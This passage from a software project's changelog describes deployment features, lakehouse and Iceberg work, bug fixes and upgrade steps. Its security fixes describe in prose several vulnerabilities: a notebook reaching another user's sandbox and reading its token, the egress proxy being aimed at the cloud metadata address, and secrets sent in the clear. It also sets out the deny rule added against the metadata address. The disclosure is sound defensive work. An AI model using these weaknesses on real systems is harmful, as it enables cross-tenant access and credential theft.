  and every notebook kernel, batch job, MCP server and model scorer starts as its own
  Fargate task, a microVM, rather than a container on a host the app shares.
  `deploy/aws` sets it up. The task's request carries no secret: CloudTrail records
  `RunTask`, so the sandbox is started with a one-time nonce and trades it at the app
  for its environment, which the app deletes as it hands it over. The preflight check
  reads the cluster and says which setting is missing. Fargate has no GPUs: GPU
  training stays on Kubernetes. Run the migration (`npx supabase db push --remote`);
  the Docker and Kubernetes backends are unchanged.
- **Run a release by its version, and roll back by version (R470).** Set
  `AGENTSWARMS_VERSION="1.7.0"` in `.env`: Compose names every image after that
  release's published one (`ghcr.io/agentswarms-fyi/<image>:1.7.0`), and
  `scripts/setup.sh` (or `setup.ps1`) pulls them and starts them with `--no-build`.
  Rolling back is the previous version and the same commands. A version that cannot
  be pulled stops the install, rather than building this checkout under the release's
  name. `AGENTSWARMS_REGISTRY` points at a mirror. Leave the version empty and nothing
  changes: Compose builds from the checkout, tagged `local`, a tag no release
  publishes. `setup-k8s.sh` takes the same two settings. Observability → Monitoring
  shows which release each instance runs, or "built from source". The image records it
  in `/app/release.json`, which `.env` cannot override. See
  [Upgrades](docs/DEPLOYMENT.md#upgrades).
- **Releases publish signed images for amd64 and arm64 (R469).** Pushing a tag
  `v<version>` runs `.github/workflows/release.yml`. It builds the seven images in
  `deploy/release/images.json` natively on each architecture and runs each image's
  smoke test (`deploy/release/smoke`). For `db-migrate` it also installs the whole
  schema from the image on an RDS-shaped database. Each image then passes the image
  scan's vulnerability gate. Only then does it push to `ghcr.io/agentswarms-fyi`,
  with an SBOM and build provenance, sign every image with Sigstore (keyless) and
  verify the signature. It writes the GitHub Release from the CHANGELOG, with every
  digest and the migrations since the last tag. A copy to Amazon ECR Public is
  optional. `npm run release:prepare -- <version>` sets the version and opens its
  CHANGELOG section; the workflow refuses a tag whose summary was never written. A
  manual run rehearses everything and publishes nothing. See
  [Releasing](docs/RELEASING.md).
- **`db-migrate`, the schema as an image (R469).** psql 17, this release's
  migrations, the plain-PostgreSQL bootstrap and the runner: `migrate`, `status`,
  `bootstrap` and `version`. A deploy runs it as a one-off task before the new app
  starts. `deploy/ci/rds-like/run.sh` runs the whole schema from it when
  `MIGRATOR_IMAGE` is set.
- **Rolling the app back one release is safe, and CI holds it so (R468).** Migrations
  expand the schema and never take away what the previous release uses. A removal or
  rename waits one release and says so with a `-- contract: public.<object>` line. A new
  CI workflow (`.github/workflows/migrations.yml`) installs the schema for real: on a
  plain PostgreSQL whose admin is not a superuser (`deploy/ci/rds-like/run.sh`), on the
  pinned `supabase/postgres`, and as an upgrade from the last release tag
  (`deploy/ci/supabase-image/run.sh --upgrade-from`). The upgrade job compares the schema
  before and after (`deploy/ci/migrations/schema-compat.mjs`) and fails on anything the
  previous release could not run on. Its first run, from v1.6.0, found the two
  sample-data functions R454 removed for security. That removal was deliberate, so its
  migration now has `-- contract:` lines for them. See
  [Rolling back one release](docs/DEPLOYMENT.md#rolling-back-one-release).
- **Supabase Realtime is optional (R468).** Set `PUBLIC_SUPABASE_REALTIME=off` where the
  database cannot run it (Amazon RDS: it needs a true superuser). The approvals inbox
  then checks for new approvals every 15 seconds while its tab is visible, and whenever
  the tab comes back into view. With Realtime on, it does the same when its connection
  fails, until the connection recovers. A new approval is announced from the rows the
  inbox loads, so it is announced either way. Until now it was announced only by the
  Realtime event, so without Realtime nobody was told a run was waiting for them.
- **The schema installs on a plain PostgreSQL: Amazon RDS and others (R467).** A
  managed database's admin is not a superuser and cannot run the `supabase/postgres`
  image's init scripts. `deploy/aws/spec/bootstrap/rds-bootstrap.sql` does what
  Supabase's services need, as that admin: the API roles (`service_role` with
  `BYPASSRLS`), the auth and storage schemas, the realtime publication and default
  privileges. `docker/db-migrate/apply-migrations.sh` then applies the migrations,
  recording them where the Supabase CLI does. `deploy/ci/rds-like/run.sh` checks all of
  it end to end on an RDS-shaped PostgreSQL 17. See
  [Plain PostgreSQL](docs/DEPLOYMENT.md#plain-postgresql-amazon-rds-and-others).
- **The lakehouse on AWS without keys (R465).** Leave `LAKEHOUSE_S3_KEY_ID` and
  `LAKEHOUSE_S3_SECRET` empty with an AWS bucket, and the app reaches it as its own AWS
  identity: an ECS task role, IRSA or Pod Identity on EKS, an instance profile, or
  `AWS_ACCESS_KEY_ID`. This is the same credential chain its AWS KMS calls use. Those
  credentials are temporary. Every request the app signs uses the ones in force, session
  token included. The engine replaces its DuckDB secret, and every customer key's copy,
  when the chain renews them five minutes before they expire. `LAKEHOUSE_S3_CREDENTIALS=chain`
  uses the chain with any store; one key without the other, or keys together with
  `chain`, is refused rather than guessed at. Installs with keys, and any other store
  without them, behave as before. See [LAKEHOUSE.md](docs/LAKEHOUSE.md#configuration).
- **The online feature store over TLS: `rediss://` (R465).** This is what a managed store
  with in-transit encryption, ElastiCache among them, needs. The certificate is always
  verified against the system's roots plus `NODE_EXTRA_CA_CERTS`; there is no switch to
  skip it.
- **One image for any environment: browser settings read at startup (R464).** Every
  `VITE_*` setting, which the build bakes into the image, now also has a `PUBLIC_*` name
  that the server reads when it starts and hands to each page as a JSON data block:
  `PUBLIC_SUPABASE_URL`, `PUBLIC_SUPABASE_PUBLISHABLE_KEY`, `PUBLIC_ADMIN_EMAIL`,
  `PUBLIC_BI_SNAPSHOT_ROWS_CAP`, `PUBLIC_GA_ID`, `PUBLIC_GTM_ID` and
  `PUBLIC_NOTEBOOK_GATEWAY_PORT`. Per setting, the `PUBLIC_` value wins, and changing it
  takes a restart instead of a rebuild. Staging and production, or one region and
  another, can now run the same image. The server also reads the `VITE_*` names from its
  own environment, so an environment made from an existing `.env` (a Kubernetes Secret)
  configures an image built without them, and nothing changes for an install that sets
  no `PUBLIC_*` value. The server refuses a service-role, `service_role` or `sb_secret_`
  key as the browser's key, because the block is sent to every visitor, and the build
  now stops if `VITE_SUPABASE_PUBLISHABLE_KEY` is one. See
  [Browser settings at runtime](docs/DEPLOYMENT.md#browser-settings-at-runtime).
- **Iceberg on the Spark engine.** A pipeline's Iceberg target runs on Spark and writes the
  same table the pandas engine writes, so a pipeline can move between engines (append,
  replace and merge). A lakehouse query on Spark reads your own Iceberg mounts from their
  catalog, at a pinned snapshot, beside lakehouse tables.
- **Iceberg maintenance from the upkeep panel:** compaction, rewriting away deletes, and
  snapshot expiry run as Spark jobs, by the catalog's owner, after a confirmation that says
  what each does.

- **Materialized views refresh only what changed.** A refresh leaves the table as it is
  when nothing the view reads changed, appends only the new rows when the view filters
  one table that only gained rows, and rebuilds otherwise; **Refresh** says which it did
  and why, and **Rebuild** recomputes every row. See
  [Materialized views](docs/LAKEHOUSE.md#materialized-views).
- **A VARIANT column survives a Python pipeline:** it goes back to a lakehouse target as
  a VARIANT (or the target column's type), where it used to land as a STRUCT or a MAP.
- **Tested against Apache Polaris 1.8.0:** OAuth2 client credentials and credentials the
  catalog vends, with an engine that holds no storage credential of its own.
- **A mounted Iceberg table reads as what it is:** format version and the v3 features in
  use, partition spec and its history, sort order, schema evolution, branches, tags and
  snapshots with the rows each left, live files, and upkeep advice with the Spark
  procedure for it. Measured against v3 tables Spark 4.1 and Iceberg 1.12 wrote. See
  [Iceberg interop](docs/LAKEHOUSE.md#iceberg-interop).
- **Time travel on a mounted Iceberg table**, to any snapshot, branch or tag.
- **Publish to Iceberg as v3, partitioned, or as an upsert by key.** v2 stays the default.
- **A lakehouse table's own history,** and the rows each snapshot changed, from DuckLake's
  change feed.
- **Partition transforms** for lakehouse tables: day, month, year, hour and bucket. The
  dialog counts the partitions a spec would make of today's rows and warns before one cuts
  a table into many small files (a 498-row table cut into 263 partitions took 150 s to
  re-insert on object storage).
- **Clustered tables keep their order:** a clustered rewrite also records its keys as
  DuckLake's sort order, so rows flushed after it are written in key order.
- **An assessment of the lakehouse,** what it covers and where it stops, with what DuckDB 2.0 would change:
  [docs/LAKEHOUSE_ASSESSMENT.md](docs/LAKEHOUSE_ASSESSMENT.md).

- **Hive Metastore as a catalog source**, read over Thrift. Tested against Hive 3.1.3
  and 4.0.1. Databases, tables, partitions, locations, formats and view SQL, with view
  lineage. See [Hive Metastore and AWS Glue](docs/DATA_SOURCES.md#hive-metastore-and-aws-glue).
- **AWS Glue Data Catalog as a catalog source**, with the same mapping. Tested against
  moto's implementation of the Glue API, not against AWS itself.
- **Bucket crawls understand a lake.** A Hive-partitioned folder is one table. A Delta,
  Iceberg or Hudi table is one asset read from its own metadata.
- **Schema history.** Each change to an asset's columns is kept, with breaking changes
  marked.
- **Storage facts on an asset:** location, table type, SerDe, partition keys and count.

### Fixed

- **The Office renderer takes python-docx 1.2.0** (R482), released June 2025; documents,
  decks and workbooks render as before. The release rehearsal also found the egress
  proxy's smoke test unable to read its own lists on Linux (a 0700 temporary
  directory, read by the proxy's own user); the image was right, the test was not.
- **A failed first seed could leave a shared sample empty or short for every tenant, for
  good (R476).** A sample counted as there once it was registered, so the next page load
  skipped it, and the refill that could have filled an empty one had no control on any
  page. A seed that fails now takes its sample back, and the next load seeds it whole. The
  refill option has gone. On an account that already has tables, a failed seed used to be
  dropped without a word; the page and the server now both log it.
- **A warehouse or connector that cannot be reached says where and why** (R474). Test
  connection of an Athena interface endpoint, or of BigQuery over Private Service
  Connect, whose certificate the app refused read "Connection saved but the test failed:
  fetch failed", and so did the row's status. A request from any HTTPS connector (the
  warehouse engines, the SaaS sources, Confluence, Teams) that fails below HTTP now names
  the origin it tried and the reason: "… could not be reached: its TLS certificate was
  not accepted (DEPTH_ZERO_SELF_SIGNED_CERT)", "… its host name does not resolve", "…
  nothing is listening there (connection refused)". For BigQuery, Google Sheets and GA4
  a failed token request is said to be that step ("BigQuery auth: …") and names the
  token host, which over Private Service Connect is not the API's. https:// at a port
  that answers plain HTTP is said to be a failed TLS handshake, here and for an Iceberg
  catalog; it was said to be a certificate. Retrying is unchanged, and Node's own error
  is kept as the cause.
- **A provider credential the form refuses says which field, in words (R471).** Saving an
  OCI Generative AI key pasted short showed Zod's issue array in the toast and the
  dialog (`[{"code":"too_small","minimum":40,"path":["oci_genai","privateKeyPem"],…}]`).
  Save, Check network path and Disconnect now answer one sentence per field, named as
  the dialog labels it: "Private Key (PEM) is too short — paste the whole PEM file, from
  its -----BEGIN line to its -----END line."
- **Security: `@azure/msal-node` 5.4.1 → 7.1.2, `minimatch` 10.2.x → 11.0.3, `glob`
  13.0.6 → 14.0.3 (R462).** Dependabot #229 (high): msal-node's authorization-code flow
  could send its parameters to an endpoint the caller did not choose. `tedious` brings it
  in through `@azure/identity`, now 4.14.1, the first release that asks for msal-node 7;
  no override is needed. #236 and #234 (medium): fixed only in new majors, which ESLint's
  parser and `react-email` do not ask for yet, so two overrides move just those copies.
  None of the three paths was reachable here (SQL Server logs in with a username and
  password; the parser reads this repository's own patterns; the app never runs the
  `react-email` CLI). Every package that changed was released by 2026-10-30, two weeks
  before. `tests/unit/dependencyFloors.test.ts` fails if any copy falls back. `deepmerge`
  (#231) has no fix and stays accepted. About 40 Pillow and CairoSVG alerts name versions
  the repository has not pinned since R404: GitHub's pip graph for `docgen-service` was
  never rebuilt after the push that carried the pins. See
  [SECURITY.md → Dependencies](./SECURITY.md#dependencies).
- **The images were named under a Docker Hub namespace nobody here owns (R470).**
  Compose and the Kubernetes manifests named this repository's images
  `agentswarms/<image>:latest`. The `agentswarms` namespace on Docker Hub is
  unregistered (measured: no such user or organisation), so anyone could have claimed
  it. Compose 5 pulls a missing image before it builds one (measured), and so does
  `docker compose pull`. A Kubernetes node without the image pulls it too. An
  install would then have run someone else's image, the Docker API proxy among them.
  They are named under `ghcr.io/agentswarms-fyi` now, which this project's GitHub
  organisation controls.
- **`setup.sh` stopped silently on an `.env` without a key it reads (R470).** Under
  `set -euo pipefail`, its `getenv` failed on grep's "no match", and
  `X="$(getenv X)"` ended the script with no message. An `.env` from before
  `QDRANT_API_KEY` existed stopped a re-run halfway through generating secrets, and
  every existing `.env` lacks `AGENTSWARMS_VERSION`. A missing key now reads as
  empty. `setup-selfhosted.sh`'s `sb_get` had the same flaw: on a stack whose `.env`
  has no `POOLER_TENANT_ID` it ended before applying its own default.
- **docgen meets Kubernetes' `restricted` Pod Security Standard (R470).** Its image
  runs as the numeric user 10001, so the kubelet can check `runAsNonRoot`, and the
  manifest now requires it. Until now it was the one pod a `restricted` namespace
  refused.
- **The installers wait for the storage service to serve, not for a column (R468).**
  `setup-selfhosted.sh` and `setup-k8s.sh` started the schema once
  `storage.buckets.public` existed. storage-api adds that column partway through its
  own migrations. R467 measured ours then locking `storage.buckets` while storage-api
  was still altering it, and one died with `deadlock detected`. Both now wait until
  storage answers `/status`, which it does only once its migrations are done.
  `setup-k8s.sh` also stops if it never does, where it used to carry on.
- **The MCP servers panel listened on a channel that never fired (R468).**
  `mcp_servers` left the realtime publication in May (its rows held `auth_token`). The
  panel now reloads when its tab comes back into view.
- **Supabase databases deleted runs and traces after 30 days, whatever retention was
  set (R467).** Two `pg_cron` jobs from May purged every swarm run, with its steps and
  edges, and every execution trace older than 30 days, nightly. They read no setting.
  The documented rule is the app's: keep everything by default, and keep a trace that
  carries a decision (the evidence behind an answer) at least
  `provenance_retention_days`, 183 by default (the EU AI Act deployer floor). The jobs
  overrode both, and a database without `pg_cron` (RDS) never had them. Migration
  `20261113000000` unschedules them wherever they exist. Nothing is deleted by it. To
  keep the old behaviour, set trace retention to 30 days under Admin -> IAM -> Settings.
- **One user's notebook could run code in another user's sandbox (R466).** Every
  sandbox serves on `:8888`: Kernel Gateway, an MCP server or a scorer. Every
  sandbox shares one Compose network, and none of them asked who was calling. Measured:
  code in sandbox A created a kernel on sandbox B, ran in it, and printed B's session
  token. Holding B's one kernel also locked B out of it. The MCP and score servers trusted that the app never exposes their port, but
  a neighbouring sandbox is not the app. Each sandbox now gets its own token,
  an HMAC of its session id under the runtime signing secret, as `KG_AUTH_TOKEN`.
  Kernel Gateway enforces it, the runners check it, and the gateway and the app send
  it. A request without it gets 401. Kubernetes installs were not exposed, because
  their kernel pods admit no traffic. See
  [DEVELOPER_WORKSPACE_RUNTIME.md](docs/DEVELOPER_WORKSPACE_RUNTIME.md#who-may-use-a-sandboxs-port).
- **A `rediss://` feature-store URL sent its password in the clear (R465).** The client
  read any scheme as plain TCP and sent `AUTH` first, so an operator who asked for TLS
  got a connection that put the password on the wire unencrypted (measured), to a store
  that then refused it. `rediss://` is TLS now; any other scheme than `redis://`,
  `valkey://`, `rediss://` or `valkeys://` is refused. The error for an unreadable
  `FEATURE_STORE_URL` no longer repeats the URL's user and password.
- **Scoped Spark credentials on AWS asked for twelve hours (R465).** A role's maximum
  session is one hour unless its owner raised it, and AWS refuses a longer request
  outright, so on AWS every run fell back to the lakehouse's own credentials. This
  follows from the code and AWS's documented limit; it was not run on AWS. The default
  there is now one hour. When the app signs as a role, the call carries its session
  token and is capped at one hour, which is AWS's limit for role chaining.
  `LAKEHOUSE_STS_DURATION_SECONDS` still sets it.
- **The one-command Kubernetes install's page had no Supabase settings (R464).**
  `scripts/setup-k8s.sh` builds the app without `VITE_*` values (`.env` never enters the
  build), so the browser had no Supabase URL and its client threw
  `process is not defined`. The installer now puts `PUBLIC_SUPABASE_URL` (default
  `http://localhost:8000`, the port-forward it prints) and the anon key in the app's
  Secret, and its closing message lists both port-forwards. Set `PUBLIC_SUPABASE_URL`
  to your Ingress for Supabase when you have one.
- **Analytics IDs are checked before they are written into a script (R464).** The consent
  banner puts the GA ID into an inline script; an ID with anything but letters, digits
  and dashes is now ignored.
- **Every restart or rolling deploy cut open chat replies mid-sentence (R463).** srvx's own
  SIGTERM handler raced the app's: both closed the server, Node failed the second close at
  once, and the app's handler then exited with the stream still open. Measured on Linux
  with a 20-tick stream and SIGTERM at 2 s: cut after 2 ticks before, all 20 after. Shutdown
  now has one handler. Readiness turns 503, then the server stops accepting and gives open
  requests `DRAIN_TIMEOUT_MS` (25 s) to finish. `docker-compose.yml` gives the app 30 s to
  stop, up from Compose's 10.
- **Intermittent 502s behind a load balancer (R463).** Node closed idle keep-alive
  connections after 5 s while an ALB keeps them 60 s or more, so the balancer could reuse
  one that was closing. The app and the notebook gateway now keep them 75 s
  (`HTTP_KEEPALIVE_TIMEOUT_MS`).
- **A quiet streamed reply could be dropped by anything in between (R463).** Chat, the
  embedded chat and analyst, A2A and the AI gateway now send an SSE comment every 15 s of
  silence (`SSE_HEARTBEAT_MS`). Every SSE client, the app's own included, ignores it.
- **The notebook gateway pings its sockets and closes them cleanly on SIGTERM (R463):**
  every 25 s, ending the ones that stopped answering, and with close code 1012 ("restarting")
  instead of dying under them.
- **Security: the database master key travelled in request headers when
  `INTERNAL_RUN_SECRET` was unset (R463).** That included requests to the JS sandbox,
  which runs users' code. The app and the sandbox now derive a secret from the key (an HMAC),
  so such installs keep working with no setting and the key stays in the process. The sandbox
  also removes it from its environment.
- **Security: the notebook egress proxy could be pointed at the cloud metadata service
  (R463).** Squid resolves an allowed domain itself, so whoever controls its DNS could aim
  it at `169.254.169.254` (or `169.254.170.2`, or loopback). Loopback and link-local
  destinations are now refused before any allow-list entry. LAN addresses such as a MinIO on
  `192.168.x.x` still work.
- **The image scan failed on valkey's zlib** (R461). A new critical advisory,
  CVE-2026-4738 in Alpine's zlib 1.3.2-r1, is in the pinned
  `valkey/valkey:8.1.11-alpine`, and no valkey build carries the fix yet. In that
  image only `apk` uses zlib, not `valkey-server`. `.github/grype-baseline.yaml`
  accepts it at that exact version with its reason, so the next valkey digest
  drops the rule. See the R461 entry in the
  [Adversarial log](docs/ADVERSARIAL_LOG.md).
- **A run's Data flow tab showed `0b` and no preview for most links** (R460).
  Recording a link read `out_<source>`, but a node writes to its `outputVar`
  when it has one, so a named output always recorded nothing. On the canvas an
  unnamed input, condition, router or evaluate node has a default of its own and
  recorded nothing either. Both runners now read where the source really wrote.
  These previews now hold real text, sealed under the owner's key and behind
  `PERSIST_PROMPT_BODIES` as R449 left them. Runs already recorded keep their
  empty previews.
- **Security: a user could rewrite a queued Spark query's plan and read another user's
  lakehouse files (R459).** The row a Spark job's sandbox is built from was writable by its
  owner, and its file list decides which prefixes the job's credential covers. Plans are
  now sealed when recorded and refused when they no longer match; migration
  `20261112000000` makes the table server-written.
- **A Delta target on Spark failed when the frame's columns changed:** "evolve" now adds
  columns there as the pandas engine does, and a replace takes the new shape.
- **A sandbox job the server refused showed only "Client error '404'":** the runner now
  shows the server's reason.
- **The upkeep panel's Spark SQL for delete files left them in place:** a rewrite without
  `remove-dangling-deletes` kept every delete file listed (measured: 832 data files
  rewritten into 1, all 520 delete files still read). The SQL, and the job, now pass it.
- **An OAuth2 Iceberg catalog saved without its "optional" server URI never attached:**
  the engine refused the secret, which is made apart from the ATTACH that names the
  endpoint. The token is now asked for at the catalog's own `/v1/oauth/tokens`. Found
  against Apache Polaris.
- **A table's Snapshots panel listed the whole lakehouse's latest twelve snapshots,**
  whatever table they touched, so a click often queried a version where nothing about
  that table had changed. It now lists the table's own.
- **"Table files are read with the lakehouse's own storage credentials" did nothing:**
  the choice was stored and never reached the engine, which asked every catalog to vend
  credentials. It now tells the catalog not to.
- **An Iceberg namespace or table with a hyphen in its name** could be listed but not
  mounted or imported.
- **The docs said AWS Glue's Iceberg endpoint worked;** it needs SigV4 signing, which is
  not offered. The docs now say so, and why.
- A VARIANT column published to Iceberg v2 failed with the catalog's bare HTTP 500; the
  dialog now says the column needs v3.
- A VARIANT, nested or JSON column was offered as an upsert key and as a cluster key; it
  is now refused in the dialogs and on the server.
- Removing a mounted schema warned that every table in it would be dropped. Only the
  mount's views go; the source's tables and files are untouched, and the dialog now says so.
- `docs/LAKEHOUSE.md` said the ETL sandbox attaches the lakehouse catalog itself; the app
  reads and loads for it, and the sandbox holds no lakehouse credential.
- A bucket with more objects than a crawl lists lost its catalog entries past the cap,
  curation included, because a crawl removes what it did not see. The cap is now 50,000,
  and a listing that reaches it removes nothing and says so.
- A catalog with more than 1,000 assets showed only the first 1,000, with no sign of it.
  A single read is capped by the API, whatever it asks for. Assets now load a page at a
  time, up to 20,000, and the page says when it holds only part.
- **The commands that apply migrations reach your project again.** Supabase CLI 3.0.0
  pushes to a local stack unless told otherwise, so `npx supabase db push` failed with a
  connection error, and `scripts/setup.sh` and `setup.ps1` failed the same way and blamed
  a missing link. Both scripts now pin the CLI and pass `--remote`, and the docs and the
  app's own messages give the command that works.
- **Adding a source starts from an empty form.** Reopening the dialog kept what the last
  source was given, including an S3 secret or a Glue key, ready for the next source to
  inherit. Secrets now go when the dialog closes.
- **A long source name no longer hides the source menus.** It pushed every source's
  Re-crawl menu out of the rail.
- **A pipeline reading a partitioned table keeps its partition columns.** They are in
  the folder paths, so a file-by-file read lost them, and on the Spark engine two levels
  of partitions matched no files at all.
- **Parquet row counts are exact.** A table of up to 500 files is counted from its
  footers. A count scaled from a sample now shows with a `≈`. One of 6,000 rows used
  to read as 5,956, with nothing to say it was an estimate.
- **Two metastores with the same table names keep their lineage apart.** A view's
  lineage stays in the catalog that reported it, and one edge is no longer listed twice.
- **A Glue region is checked** beside the field and on the server, even with an endpoint
  set, and a reply that isn't from Glue says so instead of showing a parser error.
- **Hive reports what it actually knows about Iceberg and Spark tables.** An Iceberg
  table shows its row count, and a Spark table no longer shows Spark's placeholder
  storage as its SerDe and input format.

### Upgrading

- **Apply `20261114000000` before choosing the ECS sandbox backend** (R477). It lets
  the runtime settings name `ecs` and adds the three columns and the function a Fargate
  sandbox fetches its environment through. It only adds things: either order with the
  build is safe, and the Docker and Kubernetes backends never touch them.
- **The images have new names** (R470): `ghcr.io/agentswarms-fyi/<image>:local` for a
  build from the checkout, where they were `agentswarms/<image>:latest`. Re-running
  `scripts/setup.sh` (or `docker compose up -d --build`) builds them under the new
  names. The installer clears `NOTEBOOK_RUNTIME_IMAGE` when `.env` still holds the old
  default, `agentswarms/notebook-runtime:latest`; do it by hand otherwise, or the app
  keeps starting kernels from the old name. The old images stay on disk until
  `docker image prune`. `setup-k8s.sh` deploys the new names; a cluster that loaded
  the old ones needs the new ones loaded the same way.
- **Update the notebook gateway image with the app** (R466). Sandboxes the new app
  starts refuse a gateway that sends no token, so an old gateway in front of a new app
  cannot open notebook kernels. The new gateway works with sandboxes an older app
  started, and `docker compose up -d --build` updates both. Running MCP servers and
  scorers keep working until they restart; the ones started after the update check the
  token.
- **Apply `20261111000000` first, then deploy the build** (R456). The catalog page now
  reads the new `metadata` column by name, so the new build fails on a database that does
  not have it yet. The migration only adds things, so the running build is unaffected by
  it. A bucket with Hive-partitioned folders is re-grouped on its next crawl: the
  per-folder assets are replaced by one table, and anything written on those old assets
  by hand goes with them.
- **Deploy the build first, then apply `20261110000000`** (R454). The migration drops
  the two functions the browser used to seed sample datasets with. In that order nothing
  breaks. The other way round, a new instance can't seed its samples until the build
  arrives, and existing samples are unaffected either way. Run
  `npx supabase db push --remote` from the repository folder, because the link to your
  project is saved there. To confirm it
  landed without `psql`, see the [schema audit](docs/security/README.md#the-schema-audit).
  Before you upgrade, or after, see `docs/security/assessments/2026-11-06-schema.md` for
  how to check whether a running install was affected.
- **`bash scripts/setup-selfhosted.sh` now needs `--yes` when nobody is at a
  terminal.** The Supabase CLI asks before it applies migrations, so an unattended
  install stops and says so instead of failing halfway. At a terminal, it just asks.
  A self-hosted stack that already exists keeps its data where it is.
- **Apply `20261109000000` before putting anyone under a customer key** (R452). It
  adds `user_data_tables.rows_sealed`, off by default. Either order with the build
  is safe, and nobody's reads depend on it until they are under a customer key. If
  it has not run when such a user writes rows, the write still succeeds, the dataset
  stays on the direct path, and the log says `[dataset-rows] ... was not marked`.
  Nothing is encrypted by this yet; the next round needs it.
- **Apply `20261108000000` to seal older approval requests** (R450). An approval's
  payload cannot be changed once written, so without this the pass leaves older
  swarm requests as they are, and the Customer keys card says so. It allows one
  change only: the service role, on a swarm step, from text to its sealed form.
  New requests and all notifications are sealed without it. It also adds indexes
  that keep the pass cheap.
- **Apply `20261107000000` when convenient** (R449). It adds partial indexes for
  the pass that seals older swarm run traces, so the pass stays cheap once they
  are done. Everything works without them, more slowly.
- **Apply `20261106000000` when convenient** (R448). It adds a partial index for
  the pass that seals older model call traces, so the pass stays cheap once they
  are done. Everything works without it, more slowly.
- **Apply `20261105000000` for user keys and customer keys** (R438). It adds
  `user_keys`, `customer_keys`, `customer_key_members` and the
  `destroy_customer_key` function, server-only (RLS on, no policies; the
  function is the service role's alone). Either order with the build is safe:
  until it runs, every credential is written under the deployment's key as
  before and the Customer keys card says the migration is needed. After it,
  each user gets a key at their next save; run **Re-encrypt to current key**
  once to move what was stored before onto its owners' keys. A deployment
  that rotates `PROVIDER_CREDS_SECRET` should run the sweep before removing
  the old secret from `PROVIDER_CREDS_SECRET_OLD`, as before: it now re-wraps
  the user keys instead of re-encrypting every value.
- **Apply `20261104000000` to require a private path for an Iceberg catalog**
  (R428). It adds `iceberg_catalogs.require_private`, off for every existing
  catalog. Either order with the build is safe: until it runs, every catalog
  reads as not requiring the rule, catalogs save as before, and asking for
  the rule says which migration to apply.
- **Check a Bedrock or Claude Platform on AWS private endpoint** (R427). The
  override must now be the service's own name in the integration's region:
  `bedrock-runtime.<region>.amazonaws.com` (or its FIPS or dual-stack name) or
  `vpce-….bedrock-runtime.<region>.vpce.amazonaws.com`;
  `aws-external-anthropic.<region>.api.aws` or its `vpce-…` name. An override
  saved before that is any other host now fails its next call with a message
  naming the expected name; save the integration again with that name, or
  choose **Public** or **Private DNS**. Nothing to migrate.
- **Start this build before applying `20261103000000`** (R421). The migration
  makes swarm run records (`swarm_runs`, its steps, edges and checkpoints)
  read-only to signed-in clients; the previous build wrote canvas runs from
  the browser, which the new policy refuses, so in between canvas runs would
  go untraced and Cancel would not record. It proves itself on apply.
- **A secret shared with you now goes only where its owner allows** (R419).
  Run the migrations (`20261102000000` adds `user_secrets.allowed_hosts`;
  either order with the build is safe). Every secret allows no host until its
  owner adds some under **Secrets → edit → Allowed hosts**, so a colleague's
  use of a shared secret stops, with an error naming the host to add, until
  then. Your own secrets are unaffected. Model providers, the LLM gateway,
  n8n, Firecrawl and warehouse connections check a shared secret against the
  host they send it to (R420); a notification's webhook URL takes only a
  secret you own. An ETL pipeline no longer runs on a connection shared with
  its owner: ask the connection's owner to run it, or to give you your own.
- **The lake's object store is SILO now** (R418). MinIO's own images can no
  longer be pulled, so Compose and the Kubernetes manifests run SILO, its
  maintained fork, under the same service name, volume and settings.
  `docker compose pull && docker compose up -d` replaces the container in place;
  there is nothing to run first and nothing to migrate.
- **Re-run the installer if your `.env` predates 2026-09-15** (R417). It adds
  `QDRANT_URL` and `VECTOR_STORE` when they are absent, so the bundled Qdrant is
  searched; the app copies your existing vectors into it by itself. Keep
  `VECTOR_STORE="pgvector"` to stay on Postgres.
- **Run the migrations** (`npx supabase db push`). One adds
  `ml_experiment_run_write`, which experiment logging now calls; until it
  exists, logging to a run answers 400. One adds `approvals.resumed_at`, which
  resuming a swarm run after its approval now claims. One widens the cost
  columns to unconstrained `numeric`, without rewriting the tables. One (R375)
  closes nine service-only database functions to signed-in clients and
  requires an ML or MCP API key to name a model or app its owner owns; it
  removes any existing key that does not, and fails rather than half-applies
  if any of it does not take. One (R377) narrows who may write an approval and
  makes an approval's routing immutable; it also proves itself on apply. One
  (R383) makes `execution_traces` read-only to signed-in clients — **start this
  release's build before applying it**: the previous build recorded chat and
  notebook traces as the signed-in user, which the new policy refuses, so those
  traces would go unrecorded in between. It proves itself on apply. One
  (`20261028000000`) lets the encrypted provider store hold every provider the
  save form offers — its check admitted only Bedrock, Vertex, Anthropic and
  Azure, so OCI Generative AI and Qwen keys could not be saved there — and
  Claude Platform on AWS; it also proves itself on apply. One (R389,
  `20261029000000`) limits reading a profile to its owner; it proves itself on
  apply, reading a real profile as another user and as its owner.
- **Set the default model in Admin, not in .env** (`20261031000000`). A
  superadmin sets it under **Admin → Developer runtime → AI services →
  Default model**; until then `openrouter/google/gemini-2.5-flash` is used.
  `OPENROUTER_DEFAULT_MODEL`, `SHEETS_ASSIST_MODEL`, `AI_SQL_DEFAULT_MODEL`,
  `DOCUMENT_VISION_MODEL` and `ML_ASSIST_MODEL` are no longer read; the page
  lists any still set. The migration clears the Sheets, AI SQL and vision
  model settings where they hold `openrouter/google/gemini-3-flash-preview`,
  the value the old form saved without anyone choosing it — set them again if
  you meant it.

### Added

- **Hide the BI Agent and SQL Chat panel in the Workbench.** A button in the SQL
  Editor's title row hides the panel and gives its width to the editor, and shows it
  again. The choice is kept per browser. A chat in progress and a half-typed question
  survive being hidden. While hidden, the page makes no model call for suggested
  questions, and opening the panel loads them.
- **A dataset can say its rows go through the server** (R452). A dataset is marked
  when rows are written for an owner under a customer key, and the browser then
  reads and saves that dataset's rows through the server, which holds the key, and
  not directly. A grantee reads through the same filter and mask, and a grant is
  checked before the rows are read. Users with no customer key are not touched:
  same direct reads, no new column read or written. Nothing is encrypted yet: this
  is the second of three rounds, and the third does the sealing.
- **One path for a dataset's rows on the server** (R451). Every server read and
  write of `user_data_rows` goes through `data/datasetRows.server`, in place of the
  same calls written out at each of ten files, and a test holds new code to it. No
  change in behaviour: this is the first of three rounds towards sealing the rows of
  users under a customer key, a decision recorded with its measurements in
  `docs/KEY_MANAGEMENT.md`. Rows of everyone else stay as they are.
- **Approval requests and notifications under each user's key** (R450). What a
  swarm or workflow approval shows, and every notification in the bell, is sealed
  by the app under its owner's user key. Nothing to set up, and nothing stops
  working. An approval's readers are other users: the inbox reads as the caller, so
  row-level security still decides who sees what, and the server opens only those
  rows. A canvas run raises its request through the server now. Neither is lost to
  a key problem: a request or notification that cannot be sealed is still written,
  without its text, and says so. Older ones are sealed by the hourly pass
  (`INBOX_SEAL_PER_PASS`, 2000) and **Encrypt stored files**. Emails and channel
  messages are copies that have left the app, and are not covered.
